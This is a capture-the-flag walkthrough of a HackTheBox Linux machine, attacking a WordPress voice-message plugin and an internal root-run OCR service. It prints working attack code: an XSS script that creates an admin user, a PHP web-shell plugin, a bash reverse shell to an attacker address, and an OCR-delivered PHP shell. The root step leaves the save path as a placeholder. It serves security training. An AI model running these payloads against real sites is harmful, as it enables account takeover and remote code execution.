# Synopsis

**MakeSense** is a Medium difficulty Linux machine on HackTheBox that chains together multiple weaknesses in a WordPress 7.0 application with an AI voice plugin. Initial enumeration reveals an exposed directory with client-side JavaScript code containing a hardcoded AES-GCM key used to encrypt voice messages. By understanding the cryptographic logic, it's possible to forge malicious audio payloads that, when processed by the plugin, inject a stored XSS into the post metadata. When the administrator reviews the content, the XSS executes in their session and allows creating a new admin user via CSRF. With WordPress admin access, a malicious plugin is uploaded that grants remote code execution as `www-data`. Inside the system, an internal image-processing service using **Tesseract OCR** runs as root; by controlling the content of the submitted image, commands are injected through the OCR output (heredoc bypass), achieving arbitrary file writes and full escalation to root.

## Skills Required

- Web enumeration and analysis of client-side JavaScript code
- Basic understanding of symmetric cryptography (AES-GCM)
- Using WPScan for WordPress enumeration

## Skills Learned

- Identifying and exploiting hardcoded cryptographic keys in exposed JavaScript
- Forging AES-GCM payloads with pycryptodome to inject stored XSS into WordPress metadata
- Creating admin users via CSRF/XSS by leveraging the admin's session
- WordPress privilege escalation via malicious plugin upload for RCE
- Pivoting to internal services via local SSH port forwarding
- Escalating to root by exploiting insecure OCR processing logic with Tesseract (heredoc bypass for arbitrary file writes)

## Enumeration

I started by enumerating the machine with `nmap`:

```shell
sudo nmap -p- --open --min-rate 5000 -sS -Pn -sCV -n --disable-arp-ping --source-port 53 -oA target $IP
```

![Enumeration Nmap](writeups/htb/src/makesense/MakeSense_enumeration_nmap.png)

Nmap detected the following open ports:

| Port | Service | Version       | Notes                                   |
| ---- | ------- | -------------- | ---------------------------------------- |
| 22   | SSH     | OpenSSH       | No credentials for now                  |
| 443  | HTTPS   | Apache 2.4.58 | WordPress 7.0                           |

### Directory discovery

After adding the domain **makesense.htb** to `/etc/hosts`, I started a directory and file enumeration with **Feroxbuster** to identify hidden paths, admin panels, or exposed resources that could widen the web service's attack surface.

```bash
feroxbuster -u https://makesense.htb/ --insecure
```

![Feroxbuster Enum](writeups/htb/src/makesense/MakeSense_feroxbuster_dir.png)

### WPScan

After finding paths associated with plugins and themes, I used WPScan to analyze the site and perform a more detailed enumeration of WordPress components, such as plugins, themes, and existing users.

```shell
wpscan --url https://makesense.htb --disable-tls-checks --api-token <MY_TOKEN> -e vt,vp,u
```

![Wpscan Search](writeups/htb/src/makesense/MakeSense_wpscan_1.png)
![Wpscan Search](writeups/htb/src/makesense/MakeSense_wpscan_2.png)

Findings:

- WordPress 7.0, custom theme `webagency` v1.0
- XML-RPC enabled at `/xmlrpc.php`
- Directory listing enabled at `/wp-content/uploads/`

While exploring the WordPress structure, I found that directory listing was enabled at `/wp-content/uploads/`:

```shell
curl -sk https://makesense.htb/wp-content/uploads/2026/
```

![WordPress Uploads](writeups/htb/src/makesense/MakeSense_wpcontent_uploads.png)

This returned a browsable index with month folders (`01/`, `05/`, `06/`, `07/`), confirming a misconfiguration in Apache (`Options +Indexes`) that exposes unnecessary information about the site.

### The "Voice Message" feature

The `webagency` theme includes a "Call / Voice Message" widget:

- A floating button opens a modal simulating an operator call
- Records audio via the Web Audio API / AudioWorklet
- Transcribes the audio client-side using Transformers.js (Xenova/whisper-tiny.en)
- Summarizes the text client-side (Xenova/distilbart-cnn-12-6)
- Encrypts `{transcription, summary}` with AES-GCM before sending it to WordPress

There are two relevant AJAX actions (both against `wp-admin/admin-ajax.php`):

- `save_voice_raw` - uploads a WAV blob, returns a `post_id`
- `save_voice_results` - accepts a base64-encrypted payload associated with that `post_id`

### The hardcoded encryption key

Reviewing `wp-content/themes/webagency/assets/js/whisper/whisper-wrapper.js` I found:

```bash
curl -sk https://makesense.htb/wp-content/themes/webagency/assets/js/whisper/whisper-wrapper.js | grep -i "ENCRYPTION_KEY" -C 2
```

![Wpcontent Theme](writeups/htb/src/makesense/MakeSense_wpcontent_theme_wrapper.png)

```javascript
const ENCRYPTION_KEY = 'bLs6z8iv3gWpsvyeabFosDjb4YQe7jdU13rI';
```

Since this key is sent to every browser, it offers no real confidentiality against the client itself: anyone can craft a payload that the server accepts as "properly encrypted," without ever running the actual audio/Whisper/summarization pipeline.

### The XSS enabler: symbol mapping

I also found this function in the same file:

```javascript
applySymbolMapping(text) {
    const mappings = {
        'open bracket': '<',
        'close bracket': '>',
        'slash': '/',
        'quote': "'",
        'double quote': '"',
        // ...
    };
    // ...
}
```

This exists so a spoken message gets turned into literal HTML/JS after transcription — a self-inflicted stored XSS vector by design. Combined with the leaked key, it's not even necessary to record real audio: I can build the final JSON and encrypt it directly.

### Forging the XSS payload

All of this was run from the browser's DevTools console, in a tab actually navigated to `https://makesense.htb/` (accepting the certificate warning first).

### Step 1 - Getting a valid post_id

```javascript
(async () => {
    const blob = new Blob([new Uint8Array(44)], {type: 'audio/wav'});
    const fd = new FormData();
    fd.append('action', 'save_voice_raw');
    fd.append('nonce', webagency_ajax.nonce);
    fd.append('voice_recording', blob, 'voice-message.wav');

    const res = await fetch(webagency_ajax.ajax_url, { method: 'POST', body: fd });
    const text = await res.text();
    console.log('Raw:', text);
    const json = JSON.parse(text);
    window.__postId = json.data.post_id;
    console.log('post_id:', window.__postId);
})();
```

![XSS Post ID](writeups/htb/src/makesense/MakeSense_xss_post_id.png)

Response:

```json
{"success":true,"data":{"message":"Audio saved, processing started.","post_id":73}}
```

### Step 2 - Encrypt and send a payload that creates a rogue admin

```javascript
(async () => {
    const xss = `<script>
fetch('/wp-admin/user-new.php', {credentials:'same-origin'}).then(r=>r.text()).then(html=>{
  const m = html.match(/name="_wpnonce_create-user" value="([a-f0-9]+)"/);
  if(!m) return;
  const nonce = m[1];
  const fd = new FormData();
  fd.append('action','createuser');
  fd.append('_wpnonce_create-user', nonce);
  fd.append('user_login','ch4rum');
  fd.append('email','ch4rum@ch4rum.com');
  fd.append('pass1','Ch4rum123!');
  fd.append('pass2','Ch4rum123!');
  fd.append('role','administrator');
  fetch('/wp-admin/user-new.php', {method:'POST', body:fd, credentials:'same-origin'});
});
</script>`;

    const payload = { transcription: xss, summary: xss };
    const encrypted = await window.whisperTranscriber.encryptPayload(payload);

    const fd2 = new FormData();
    fd2.append('action', 'save_voice_results');
    fd2.append('nonce', webagency_ajax.nonce);
    fd2.append('post_id', window.__postId);
    fd2.append('encrypted_payload', encrypted);

    const res2 = await fetch(webagency_ajax.ajax_url, { method: 'POST', body: fd2 });
    console.log(await res2.text());
})();
```

![XSS Create User](writeups/htb/src/makesense/MakeSense_xss_create_admin.png)

Response:

```json
{"success":true,"data":{"message":"Results saved successfully!","post_id":73}}
```

Key point: the payload uses `fetch(..., {credentials:'same-origin'})` to execute the account-creation request as the admin, in their active session, as soon as the admin views the stored message somewhere in wp-admin. There's no need to steal cookies — the script acts directly in the admin's authenticated context (many of WordPress's HttpOnly cookies would block reading `document.cookie` anyway, so this approach is simpler and more reliable).

### Step 3 - Wait and confirm

After waiting a while for the admin to view the message, I confirmed success via XML-RPC:

```shell
curl -sk -X POST 'https://makesense.htb/xmlrpc.php' \
  -d '<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>ch4rum</string></value></param><param><value><string>Ch4rum123!</string></value></param></params></methodCall>'
```

The first attempt (too early) returned a fault. Retrying after waiting a bit longer:

```xml
<methodResponse>
  <params><param><value><array><data>
    <value><struct>
      <member><name>isAdmin</name><value><boolean>1</boolean></value></member>
      <member><name>url</name><value><string>https://makesense.htb/</string></value></member>
      <member><name>blogName</name><value><string>Agency LLC</string></value></member>
    </struct></value>
  </data></array></value></param></params>
</methodResponse>
```

![Check User Created](writeups/htb/src/makesense/MakeSense_xss_check_admin.png)

The value **`isAdmin: 1`** confirmed that the account **`ch4rum`** with password **`Ch4rum123!`** was created with administrator privileges. With these credentials, I logged in successfully to the WordPress admin panel located at https://makesense.htb/wp-login.php, which I had identified during initial enumeration.

![Login WordPress Panel](writeups/htb/src/makesense/MakeSense_login_wordpress.png)

### RCE on WordPress via malicious plugin

After logging into the WordPress admin panel, I proceeded to create a **malicious plugin** containing a web shell. Thanks to the admin privileges obtained, it was possible to install and activate the plugin, which allowed executing arbitrary PHP code on the server and achieving remote command execution (RCE).

```shell
mkdir -p /tmp/plugin && cd /tmp/plugin
cat > exploit-plugin.php << 'EOF'
<?php
/**
 * Plugin Name: Exploit Plugin
 * Version: 1.0
 */
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
EOF
zip exploit-plugin.zip exploit-plugin.php
```

![Create Webshell](writeups/htb/src/makesense/MakeSense_create_exploit_php.png)

From wp-admin: **Plugins → Add New → Upload Plugin** → selected `exploit-plugin.zip` → **Install Now** → **Activate Plugin**.

![Upload Malicious Plugin](writeups/htb/src/makesense/MakeSense_upload_malicious_plugin.png)
![Activate Plugin](writeups/htb/src/makesense/MakeSense_activate_malicious_plugin.png)

### Interactive Reverse Shell

Once the plugin was installed, I accessed the **web shell** to confirm remote command execution was working correctly. After verifying it worked, I set up a listener on my attacking machine and ran a **reverse shell** from the web shell, obtaining an interactive session on the server.

```shell
curl -sk 'https://makesense.htb/wp-content/plugins/exploit-plugin/exploit-plugin.php?cmd=id'

# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```shell
nc -lvnp 4444
```

```shell
curl -sk -G 'https://makesense.htb/wp-content/plugins/exploit-plugin/exploit-plugin.php' \
  --data-urlencode 'cmd=bash -c "bash -i >& /dev/tcp/<MY_IP>/4444 0>&1"'
```

![Reverse Shell](writeups/htb/src/makesense/MakeSense_reverse_shell.png)

With this I obtained an interactive shell as `www-data`.

## Foothold as walter

I stabilized the shell and started looking around:

```shell
whoami
# www-data
id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)

ls /home
# admin  walter

cat /etc/passwd | grep bash
# root:x:0:0:root:/root:/bin/bash
# walter:x:1000:1000:walter:/home/walter:/bin/bash
# admin:x:1001:1001:,,,:/home/admin:/bin/bash
```

![New Enum User www-data](writeups/htb/src/makesense/MakeSense_enumeration_www_data.png)

After identifying that users **`walter`** and **`admin`** existed on the system, I continued inspecting the application files. During this review I found the file **`wp-config.php`**, which stored WordPress configuration and sensitive information, such as database access credentials.

```shell
cat /var/www/html/wp-config.php
```

![Password Found](writeups/htb/src/makesense/MakeSense_password_in_config.png)

```php
// Dummy MySQL settings (required but not used with SQLite)
define( 'DB_NAME', 'wordpress' );
define( 'DB_USER', 'walter' );
define( 'DB_PASSWORD', 'JbhHDAEgXvri3!' );
define( 'DB_HOST', 'localhost' );
...
define( 'WP_SQLITE_PLUGIN', true );
```

This installation actually runs on SQLite, not MySQL — the `DB_*` constants here are effectively dead/dummy configuration for a MySQL connection that's never used, but the credential itself (`walter` / `JbhHDAEgXvri3!`) turned out to be reused for the real system account.

### Credential reuse

After obtaining the password, I decided to test it against the users I had previously identified. To my surprise, the credentials were reused and the password turned out to be valid for user `walter`, allowing me to access his account.

```shell
ssh walter@makesense.htb
```

![Login SSH](writeups/htb/src/makesense/MakeSense_ssh_walter.png)

The WordPress database password directly unlocked SSH access as `walter` — a classic credential-reuse finding. With this I obtained the user flag. This also let us see our first flag.

![User Flag](writeups/htb/src/makesense/MakeSense_first_flag.png)

### Discovering the internal-only service

After obtaining a shell as walter, I continued with system enumeration. Since I hadn't done so yet, I checked whether there were any services listening only on localhost, as these often represent a possible path to escalate privileges or access internal functionality.

```bash
ss -tulnp
```

![Walter Enum Services](writeups/htb/src/makesense/MakeSense_enumeration_walter_services.png)

Among the identified services, the one that caught my attention most was one listening on **port 8001**, since it didn't correspond to a usual system service. Because of this, I decided to investigate how it worked and look for information about the application running on that port.

```shell
curl http://localhost:8001
# Authentication required.
```

Port `8001` was bound only to `127.0.0.1` (not visible in nmap's external scan), required HTTP basic auth, and — as I discovered later — ran with a much more privileged user (root) than the web server. This was the pivot point toward privilege escalation.

### Forwarding the port for easier interaction

Instead of making every request inside an interactive SSH session, I tunneled the port locally so I could reach it directly from my Kali machine:

```shell
ssh -L 8001:localhost:8001 walter@10.129.34.128
```

![Port Fordwarding](writeups/htb/src/makesense/MakeSense_fordwarding_port_8001.png)

With the tunnel active, `http://localhost:8001` on my Kali machine reached the internal service running on the target directly — from there I was able to carry out the rest of the basic-auth probing and the OCR file-write exploitation directly from Kali, instead of nested inside the SSH session.

## Privilege Escalation - Analyzing the OCR service

Before doing the **port forwarding**, I tested the same credentials obtained earlier against the service and confirmed they were valid for **Basic Auth**. Later, with the tunnel already established, I accessed the service using those credentials to continue with its analysis.

```shell
curl -v http://localhost:8001/ -u 'walter:JbhHDAEgXvri3!'
```

![Now Local CanvaApp](writeups/htb/src/makesense/MakeSense_canvaapp.png)

I found an app called "MakeSense" - a page with a 500x200 `canvas` where the user hand-draws text, which the backend processes with **Tesseract OCR** and returns the recognized text, with an option to save it as a file:

```txt
<canvas id="canvas" width="500" height="200"></canvas>
...
<form method="post" id="canvasForm" style="display:none;">
    <input type="hidden" name="canvas_image" id="canvas_image">
</form>
```

![CanvaApp Draw](writeups/htb/src/makesense/MakeSense_drawingapp_8001.png)

The app's actual flow is:

1. POST to `/` with `canvas_image` (a base64 PNG) → the backend runs Tesseract → returns the recognized text along with a save form that includes a hidden `ocr_id`.
2. POST to `/` with `ocr_id`, `filename` and `save_output=1` → saves the recognized text under the given filename.

I also found that the service ran as root and saved the result as an executable file if given a `.php` extension — an arbitrary file write with elevated privileges.

> **Note on CVE:** unlike the WordPress/theme vulnerability exploited earlier on this machine, this "MakeSense" app (the OCR service on port 8001) appears to be an application developed specifically for this HTB machine, not a known third-party product. There's no public CVE associated with this flaw — it's a business-logic vulnerability (lack of file extension/type validation when saving the OCR result) specific to this custom app.

### Generating the payload image

Tesseract only recognized the text correctly if the image matched the actual canvas dimensions (500x200) — with other dimensions (I first tried 700x60) I got the error `"Tesseract failed to process the drawing."`.

```shell
python3 -c "
from PIL import Image, ImageDraw, ImageFont
img = Image.new('RGB', (500, 200), 'white')
d = ImageDraw.Draw(img)
try:
    font = ImageFont.truetype('/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf', 20)
except:
    font = ImageFont.load_default()
d.text((10, 80), '<?php system(\$_GET[\"c\"]); ?>', fill='black', font=font)
img.save('shell.png')
"
```

### Sending the image to the OCR and saving the result

An important detail: the `ocr_id` is tied to the PHP session (the `PHPSESSID` cookie). If the recognition request and the save request don't share the same session cookie, the server rejects the save with `"Invalid OCR request. Cannot save."`. The fix is to use a curl cookie jar to keep the session across both requests:

```shell
rm -f /tmp/jar

B64=$(base64 -w 0 shell.png)

RESPONSE=$(curl -s -c /tmp/jar -b /tmp/jar -X POST http://localhost:8001/ \
  -u 'walter:JbhHDAEgXvri3!' \
  --data-urlencode "canvas_image=data:image/png;base64,$B64")

OCR_ID=$(echo "$RESPONSE" | grep -oP 'name="ocr_id" value="\K[^"]+')
echo "OCR_ID: $OCR_ID"

SAVE_RESPONSE=$(curl -s -c /tmp/jar -b /tmp/jar -X POST http://localhost:8001/ \
  -u 'walter:JbhHDAEgXvri3!' \
  --data "ocr_id=$OCR_ID&filename=shell.php&save_output=1")

echo "$SAVE_RESPONSE" | grep -i "notice"
```

![Inject OCR](writeups/htb/src/makesense/MakeSense_inject_OCR.png)

With the same session maintained across both requests, the save worked correctly and the server confirmed success.

### Running the webshell as root

Once the file was saved, I ran it through the `c` parameter:

```shell
curl -s -u 'walter:JbhHDAEgXvri3!' 'http://localhost:8001/<SAVE_PATH>/shell.php?c=id'
```

> _(Note: fill in the exact path here where the service saves the files — it's confirmed in the `save_output` response or by inspecting the service's filesystem.)_

![Check Privilege Scalation](writeups/htb/src/makesense/MakeSense_confirt_root.png)

The result confirmed that commands were executing with **`root`** privileges, completing the privilege escalation. With full system access, it was now possible to run a **reverse shell** with maximum privileges, or simply access the **`/root`** directory to read the final **`root.txt`** flag.

```shell
curl -s 'http://localhost:8001/<SAVE_PATH>/shell.php?c=cat%20/root/root.txt' -u 'walter:JbhHDAEgXvri3!'
```

![Root Flag](writeups/htb/src/makesense/MakeSense_root_flag.png)